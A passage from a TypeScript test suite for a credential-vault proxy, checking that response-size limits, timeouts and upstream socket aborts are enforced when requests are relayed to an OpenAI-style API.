      const token = await agentToken(boundedDeps, account.id);
      const reference = await storeCred({ server: boundedServer, deps: boundedDeps }, cookie, "OpenAI");

      const basePolicy = {
        routes: [{ host: "api.openai.com", path_prefixes: ["/v1/"], methods: ["GET"] }],
        strict_address_blocking: true,
      };

      // 1. Small response within tighter policy `max_response_bytes: 32` succeeds.
      const smallStartedAt = Date.now();
      const smallOk = await boundedServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy: { ...basePolicy, max_response_bytes: 32, timeout_ms: 100 },
          http: { method: "GET", url: "https://api.openai.com/v1/ok" },
        },
      });
      expect(smallOk.statusCode).toBe(200);
      expectDispatchBudget(smallStartedAt, 100);

      // 2. Declared Content-Length exceeding tighter `max_response_bytes` is rejected.
      const declaredTooBig = await boundedServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy: { ...basePolicy, max_response_bytes: 32 },
          http: { method: "GET", url: "https://api.openai.com/v1/declared-oversized" },
        },
      });
      expect(declaredTooBig.statusCode).toBe(502);
      expect(declaredTooBig.json()).toMatchObject({ error: "response_too_large" });

      // 3. Undeclared/streamed 80-byte response exceeds tighter `max_response_bytes: 32` (under server 128B cap).
      const streamTooBig = await boundedServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy: { ...basePolicy, max_response_bytes: 32 },
          http: { method: "GET", url: "https://api.openai.com/v1/stream-oversized" },
        },
      });
      expect(streamTooBig.statusCode).toBe(502);
      expect(streamTooBig.json()).toMatchObject({ error: "response_too_large" });

      // 4. Policy asking for `max_response_bytes: 1_000_000` is capped at server's own 128B limit.
      const serverCapTooBig = await boundedServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy: { ...basePolicy, max_response_bytes: 1_000_000 },
          http: { method: "GET", url: "https://api.openai.com/v1/server-cap-oversized" },
        },
      });
      expect(serverCapTooBig.statusCode).toBe(502);
      expect(serverCapTooBig.json()).toMatchObject({ error: "response_too_large" });

      // 5. Stalled headers honor tighter `timeout_ms: 40` and return 504 timeout.
      const t0 = Date.now();
      const stalledHeaders = await boundedServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy: { ...basePolicy, timeout_ms: 40 },
          http: { method: "GET", url: "https://api.openai.com/v1/stall-headers" },
        },
      });
      expect(stalledHeaders.statusCode).toBe(504);
      expect(stalledHeaders.json()).toMatchObject({ error: "timeout" });
      expect(Date.now() - t0).toBeLessThan(1000);
      expectDispatchBudget(t0, 40);

      // 6. Stalled body stream honors tighter `timeout_ms: 40`, returns 504 timeout, and destroys the stream.
      const stalledBody = await boundedServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy: { ...basePolicy, timeout_ms: 40 },
          http: { method: "GET", url: "https://api.openai.com/v1/stall-body" },
        },
      });
      expect(stalledBody.statusCode).toBe(504);
      expect(stalledBody.json()).toMatchObject({ error: "timeout" });
      expect(stalledBodyDestroyed).toBe(true);

      // 7. Policy asking for `timeout_ms: 60_000` is capped at server's own 180ms (90+90) budget.
      const t1 = Date.now();
      const serverCapTimeout = await boundedServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy: { ...basePolicy, timeout_ms: 60_000 },
          http: { method: "GET", url: "https://api.openai.com/v1/stall-headers" },
        },
      });
      expect(serverCapTimeout.statusCode).toBe(504);
      expect(serverCapTimeout.json()).toMatchObject({ error: "timeout" });
      expect(Date.now() - t1).toBeLessThan(1000);
      expectDispatchBudget(t1, 180);
    } finally {
      await boundedServer.close();
    }
  });

  it("aborts the real upstream socket and returns HTTP 504 when policy timeout_ms expires before headers or mid-body", async () => {
    let resolveHeaderSocketClosed!: () => void;
    const headerSocketClosed = new Promise<void>((r) => {
      resolveHeaderSocketClosed = r;
    });
    let resolveBodySocketClosed!: () => void;
    const bodySocketClosed = new Promise<void>((r) => {
      resolveBodySocketClosed = r;
    });
    const activeIntervals = new Set<ReturnType<typeof setInterval>>();

    const upstream = createServer((req, res) => {
      if (req.url === "/v1/stall-headers") {
        // Periodically send 100 Continue so a socket inactivity timer alone cannot fire;
        // only aborting the outbound request via AbortSignal closes the connection on deadline.
        const iv = setInterval(() => {
          if (!res.destroyed && !req.socket.destroyed) {
            res.writeContinue();
          }
        }, 20);
        activeIntervals.add(iv);
        req.socket.once("close", () => {
          clearInterval(iv);
          activeIntervals.delete(iv);
          resolveHeaderSocketClosed();
        });
        return;
      }
      if (req.url === "/v1/stall-body") {
        res.writeHead(200, { "content-type": "text/plain" });
        res.write("a");
        const iv = setInterval(() => {
          if (!res.destroyed && !req.socket.destroyed) {
            res.write("a");
          }
        }, 20);
        activeIntervals.add(iv);
        req.socket.once("close", () => {
          clearInterval(iv);
          activeIntervals.delete(iv);
          resolveBodySocketClosed();
        });
        return;
      }
      res.writeHead(200, { "content-type": "text/plain" });
      res.end("ok");
    });

    await new Promise<void>((resolve) => upstream.listen(0, "127.0.0.1", resolve));
    const port = (upstream.address() as AddressInfo).port;

    const realSocketDeps = buildInMemoryDeps({ sessionSecret: SESSION_SECRET });
    const realSocketServer = await buildServer({
      deps: realSocketDeps,
      proxyExecutor: new HttpProxyExecutor({
        // Use real `defaultDispatch` (no injected `dispatch`), allowing loopback HTTP for this test.
        allowInsecureHttp: true,
        blockPrivate: false,
        lookupAll: async () => [{ address: "127.0.0.1", family: 4 }],
        headersTimeoutMs: 5000,
        bodyTimeoutMs: 5000,
      }),
    });

    try {
      const account = await realSocketDeps.accountStore.createAccount("sock@example.test", "Sock");
      const cookie = await webCookie(realSocketDeps, account.id);
      const token = await agentToken(realSocketDeps, account.id);
      const reference = await storeCred(
        { server: realSocketServer, deps: realSocketDeps },
        cookie,
        "OpenAI",
      );

      const policy = {
        routes: [{ host: "api.openai.com", path_prefixes: ["/v1/"], methods: ["GET"] }],
        timeout_ms: 80,
      };

      // 1. Pre-headers stall: returns HTTP 504 promptly AND closes the real upstream TCP socket.
      const t0 = Date.now();
      const headerTimeoutRes = await realSocketServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy,
          http: { method: "GET", url: `http://api.openai.com:${port}/v1/stall-headers` },
        },
      });
      expect(headerTimeoutRes.statusCode).toBe(504);
      expect(headerTimeoutRes.json()).toMatchObject({ error: "timeout" });
      expect(Date.now() - t0).toBeLessThan(1500);
      await Promise.race([
        headerSocketClosed,
        new Promise<never>((_, reject) =>
          setTimeout(() => reject(new Error("upstream socket stayed open after pre-header timeout")), 1500),
        ),
      ]);

      // 2. Mid-body trickle stall: returns HTTP 504 promptly AND closes the real upstream TCP socket.
      const t1 = Date.now();
      const bodyTimeoutRes = await realSocketServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          redact_echoes: true,
          policy,
          http: { method: "GET", url: `http://api.openai.com:${port}/v1/stall-body` },
        },
      });
      expect(bodyTimeoutRes.statusCode).toBe(504);
      expect(bodyTimeoutRes.json()).toMatchObject({ error: "timeout" });
      expect(Date.now() - t1).toBeLessThan(1500);
      await Promise.race([
        bodySocketClosed,
        new Promise<never>((_, reject) =>
          setTimeout(() => reject(new Error("upstream socket stayed open after mid-body timeout")), 1500),
        ),
      ]);
    } finally {
      for (const iv of activeIntervals) clearInterval(iv);
      activeIntervals.clear();
      await realSocketServer.close();
      upstream.closeAllConnections?.();
      await new Promise<void>((resolve) => upstream.close(() => resolve()));
    }
  });
});
